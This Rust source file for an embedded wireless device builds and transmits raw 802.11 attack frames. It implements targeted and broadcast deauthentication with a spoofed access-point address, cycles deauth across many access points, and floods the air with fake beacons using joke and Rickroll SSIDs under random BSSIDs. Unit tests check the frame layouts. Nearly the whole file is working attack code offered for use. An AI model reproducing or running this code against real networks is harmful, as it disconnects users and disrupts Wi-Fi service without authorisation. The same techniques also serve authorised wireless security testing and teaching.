//! Raw 802.11 attack frames: targeted/broadcast deauthentication and beacon spam.
//!
//! Reuses `super::raw_tx::{set_channel, send_raw_80211}`; zero heap — fixed
//! stack buffers and static SSID tables only. Async bursts yield between
//! frames so the cooperative executor is never blocked.

#[cfg(target_arch = "xtensa")]
use embassy_futures::yield_now;
#[cfg(target_arch = "xtensa")]
use embassy_time::{Duration, Timer};

#[cfg(target_arch = "xtensa")]
use super::raw_tx::{RawTxError, RawTxInterface, send_raw_80211, set_channel};

pub const DEAUTH_FRAME_LEN: usize = 26;
pub const DEAUTH_REASON_UNSPECIFIED: u16 = 0x0007;
pub const BEACON_FRAME_MAX_LEN: usize = 109;
pub const BROADCAST_MAC: [u8; 6] = [0xFF; 6];
pub const BEACON_CHANNELS: [u8; 3] = [1, 6, 11];

#[cfg(target_arch = "xtensa")]
const DEAUTH_BURST_COUNT: u32 = 3;

#[cfg(target_arch = "xtensa")]
const FUNNY_SSIDS: &[&[u8]] = &[
    b"Mom Use This One",
    b"Abraham Linksys",
    b"Benjamin FrankLAN",
    b"Martin Router King",
    b"Pretty Fly for a Wi-Fi",
    b"Bill Wi the Science Fi",
    b"I Believe Wi Can Fi",
    b"FBI Surveillance Van 4",
    b"Area 51 Test Site",
    b"404 Wi-Fi Unavailable",
    b"Titanic Syncing",
    b"Test Wi-Fi Please Ignore",
    b"The Creep Next Door",
    b"Hide Yo Kids, Hide Yo Wi-Fi",
    b"Free Public Wi-Fi",
    b"Get Your Own Damn Wi-Fi",
];

#[cfg(target_arch = "xtensa")]
const RICKROLL_SSIDS: &[&[u8]] = &[
    b"01 Never gonna give you up",
    b"02 Never gonna let you down",
    b"03 Never gonna run around",
    b"04 and desert you",
    b"05 Never gonna make you cry",
    b"06 Never gonna say goodbye",
    b"07 Never gonna tell a lie",
    b"08 and hurt you",
];

const BEACON_RATES_IE: [u8; 10] = [0x01, 0x08, 0x82, 0x84, 0x8B, 0x96, 0x24, 0x30, 0x48, 0x6C];
const BEACON_RSN_IE: [u8; 26] = [
    0x30, 0x18, 0x01, 0x00, 0x00, 0x0F, 0xAC, 0x02, 0x02, 0x00, 0x00, 0x0F, 0xAC, 0x04, 0x00, 0x0F,
    0xAC, 0x04, 0x01, 0x00, 0x00, 0x0F, 0xAC, 0x02, 0x00, 0x00,
];

#[allow(dead_code)]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum BeaconSpamMode {
    Funny,
    Rickroll,
    Random,
}

/// One broadcast-deauth target AP (BSSID + its channel, for all-AP cycling).
#[allow(dead_code)]
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct ApTarget {
    pub bssid: [u8; 6],
    pub channel: u8,
}

#[cfg(target_arch = "xtensa")]
fn next_seq(seq: &mut u16) -> u16 {
    let s = *seq & 0x0FFF;
    *seq = s.wrapping_add(1) & 0x0FFF;
    s
}

fn next_u64(state: &mut u64) -> u64 {
    let mut x = *state;
    if x == 0 {
        x = 0x9E37_79B9_7F4A_7C15;
    }
    x ^= x >> 12;
    x ^= x << 25;
    x ^= x >> 27;
    *state = x;
    x.wrapping_mul(0x2545_F491_4F6C_DD1D)
}

/// Builds a 26-byte deauth frame: FC `0xC0`, duration `0xFFFF`, reason `0x0007`.
pub fn build_deauth_frame(
    dest: &[u8; 6],
    src: &[u8; 6],
    bssid: &[u8; 6],
    seq: u16,
) -> [u8; DEAUTH_FRAME_LEN] {
    let mut frame = [0u8; DEAUTH_FRAME_LEN];
    frame[0] = 0xC0;
    frame[1] = 0x00;
    frame[2] = 0xFF;
    frame[3] = 0xFF;
    frame[4..10].copy_from_slice(dest);
    frame[10..16].copy_from_slice(src);
    frame[16..22].copy_from_slice(bssid);
    let sc = (seq << 4).to_le_bytes();
    frame[22] = sc[0];
    frame[23] = sc[1];
    frame[24..26].copy_from_slice(&DEAUTH_REASON_UNSPECIFIED.to_le_bytes());
    frame
}

#[cfg(target_arch = "xtensa")]
async fn send_deauth_frame(
    dest: &[u8; 6],
    ap: &[u8; 6],
    seq: &mut u16,
) -> Result<u32, RawTxError> {
    let mut sent = 0u32;
    for _ in 0..DEAUTH_BURST_COUNT {
        let frame = build_deauth_frame(dest, ap, ap, next_seq(seq));
        send_raw_80211(RawTxInterface::Sta, &frame, false)?;
        sent += 1;
        yield_now().await;
    }
    Ok(sent)
}

/// Targeted deauth: AP -> client (`dest=client`, spoofed `src/bssid=ap`) on `channel`.
#[cfg(target_arch = "xtensa")]
pub async fn send_deauth_targeted(
    client: &[u8; 6],
    ap: &[u8; 6],
    channel: u8,
    seq: &mut u16,
) -> Result<u32, RawTxError> {
    set_channel(channel)?;
    send_deauth_frame(client, ap, seq).await
}

/// Broadcast deauthAll: `dest=FF:FF:FF:FF:FF:FF`, spoofed `src/bssid=ap` on `channel`.
#[cfg(target_arch = "xtensa")]
pub async fn send_deauth_broadcast(
    ap: &[u8; 6],
    channel: u8,
    seq: &mut u16,
) -> Result<u32, RawTxError> {
    set_channel(channel)?;
    send_deauth_frame(&BROADCAST_MAC, ap, seq).await
}

/// All-AP broadcast cycling: one broadcast burst per entry in `targets`
/// (each on its own channel), yielding between APs.
#[cfg(target_arch = "xtensa")]
#[allow(dead_code)]
pub async fn send_deauth_cycle(
    targets: &[ApTarget],
    seq: &mut u16,
) -> Result<u32, RawTxError> {
    let mut sent = 0u32;
    for target in targets {
        set_channel(target.channel)?;
        sent += send_deauth_frame(&BROADCAST_MAC, &target.bssid, seq).await?;
        yield_now().await;
    }
    Ok(sent)
}

/// Generates a unicast, locally-administered BSSID from the PRNG `state`.
pub fn random_local_bssid(state: &mut u64, out: &mut [u8; 6]) {
    for byte in out.iter_mut() {
        *byte = (next_u64(state) >> 56) as u8;
    }
    out[0] = (out[0] & 0xFC) | 0x02;
}

/// Builds a beacon frame into `out`, returning its length (`<=109`).
/// Layout: FC `0x80`, broadcast DA, `src=bssid=bssid`, SSID/rates/DS-channel/RSN IEs.
pub fn build_beacon_frame(
    bssid: &[u8; 6],
    ssid: &[u8],
    channel: u8,
    seq: u16,
    out: &mut [u8; BEACON_FRAME_MAX_LEN],
) -> usize {
    let ssid_len = ssid.len().min(32);
    out.fill(0);
    out[0] = 0x80;
    out[4..10].copy_from_slice(&BROADCAST_MAC);
    out[10..16].copy_from_slice(bssid);
    out[16..22].copy_from_slice(bssid);
    let sc = (seq << 4).to_le_bytes();
    out[22] = sc[0];
    out[23] = sc[1];
    out[32..34].copy_from_slice(&100u16.to_le_bytes()); // beacon interval (TU)
    out[34..36].copy_from_slice(&0x0011u16.to_le_bytes()); // ESS + Privacy
    out[36] = 0x00; // SSID IE
    out[37] = ssid_len as u8;
    out[38..38 + ssid_len].copy_from_slice(&ssid[..ssid_len]);
    let mut pos = 38 + ssid_len;
    out[pos..pos + 10].copy_from_slice(&BEACON_RATES_IE);
    pos += 10;
    out[pos] = 0x03; // DS Parameter Set IE
    out[pos + 1] = 0x01;
    out[pos + 2] = channel;
    pos += 3;
    out[pos..pos + 26].copy_from_slice(&BEACON_RSN_IE);
    pos + 26
}

#[cfg(target_arch = "xtensa")]
fn random_ssid(state: &mut u64, out: &mut [u8; 32]) -> usize {
    const CHARSET: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let len = 7 + (next_u64(state) % 14) as usize; // 7..=20
    for byte in out[..len].iter_mut() {
        *byte = CHARSET[(next_u64(state) as usize) % CHARSET.len()];
    }
    len
}

/// Beacon spam: `rounds` passes over channels 1/6/11. Each channel burst sends
/// every SSID of `mode` (16 random SSIDs for `Random`) under a fresh
/// locally-administered BSSID, yielding after every frame/channel.
#[cfg(target_arch = "xtensa")]
pub async fn run_beacon_spam(
    mode: BeaconSpamMode,
    rounds: u32,
    seed: &mut u64,
    seq: &mut u16,
) -> Result<u32, RawTxError> {
    let mut sent = 0u32;
    let mut frame = [0u8; BEACON_FRAME_MAX_LEN];
    let mut bssid = [0u8; 6];
    let mut rand_ssid = [0u8; 32];
    for _ in 0..rounds {
        for &channel in &BEACON_CHANNELS {
            set_channel(channel)?;
            match mode {
                BeaconSpamMode::Funny | BeaconSpamMode::Rickroll => {
                    let list = if mode == BeaconSpamMode::Funny {
                        FUNNY_SSIDS
                    } else {
                        RICKROLL_SSIDS
                    };
                    for ssid in list {
                        random_local_bssid(seed, &mut bssid);
                        let len = build_beacon_frame(&bssid, ssid, channel, next_seq(seq), &mut frame);
                        send_raw_80211(RawTxInterface::Sta, &frame[..len], false)?;
                        sent += 1;
                        yield_now().await;
                    }
                }
                BeaconSpamMode::Random => {
                    for _ in 0..16 {
                        random_local_bssid(seed, &mut bssid);
                        let ssid_len = random_ssid(seed, &mut rand_ssid);
                        let len = build_beacon_frame(
                            &bssid,
                            &rand_ssid[..ssid_len],
                            channel,
                            next_seq(seq),
                            &mut frame,
                        );
                        send_raw_80211(RawTxInterface::Sta, &frame[..len], false)?;
                        sent += 1;
                        yield_now().await;
                    }
                }
            }
            Timer::after(Duration::from_millis(10)).await;
        }
    }
    Ok(sent)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deauth_frame_layout_and_seq_control_le() {
        let dest = [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF];
        let src = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];
        let bssid = [0x11, 0x22, 0x33, 0x44, 0x55, 0x66];
        let seq = 0x0123u16;

        let frame = build_deauth_frame(&dest, &src, &bssid, seq);
        assert_eq!(frame.len(), DEAUTH_FRAME_LEN);
        assert_eq!(&frame[0..4], &[0xC0, 0x00, 0xFF, 0xFF]);
        assert_eq!(&frame[4..10], &dest);
        assert_eq!(&frame[10..16], &src);
        assert_eq!(&frame[16..22], &bssid);
        // Little-endian Sequence Control: bits 0..3 = frag (0), bits 4..15 = seq (0x0123 -> 0x1230 LE = [0x30, 0x12])
        assert_eq!(&frame[22..24], &(seq << 4).to_le_bytes());
        assert_eq!(&frame[22..24], &[0x30, 0x12]);
        // Reason code 0x0007 little-endian
        assert_eq!(&frame[24..26], &[0x07, 0x00]);
    }

    #[test]
    fn beacon_frame_ssid_channel_and_seq_control_le() {
        let bssid = [0x02, 0x12, 0x34, 0x56, 0x78, 0x9A];
        let ssid = b"TestAP";
        let channel = 6u8;
        let seq = 0x0045u16;
        let mut buf = [0u8; BEACON_FRAME_MAX_LEN];

        let len = build_beacon_frame(&bssid, ssid, channel, seq, &mut buf);
        assert_eq!(len, 38 + ssid.len() + 10 + 3 + 26);
        assert_eq!(&buf[0..2], &[0x80, 0x00]);
        assert_eq!(&buf[4..10], &BROADCAST_MAC);
        assert_eq!(&buf[10..16], &bssid);
        assert_eq!(&buf[16..22], &bssid);
        assert_eq!(&buf[22..24], &(seq << 4).to_le_bytes());
        assert_eq!(&buf[22..24], &[0x50, 0x04]);
        // SSID IE
        assert_eq!(buf[36], 0x00);
        assert_eq!(buf[37] as usize, ssid.len());
        assert_eq!(&buf[38..38 + ssid.len()], ssid);
        // DS Parameter Set (channel) IE follows 10-byte Supported Rates IE
        let ds_pos = 38 + ssid.len() + 10;
        assert_eq!(&buf[ds_pos..ds_pos + 3], &[0x03, 0x01, channel]);
    }
}
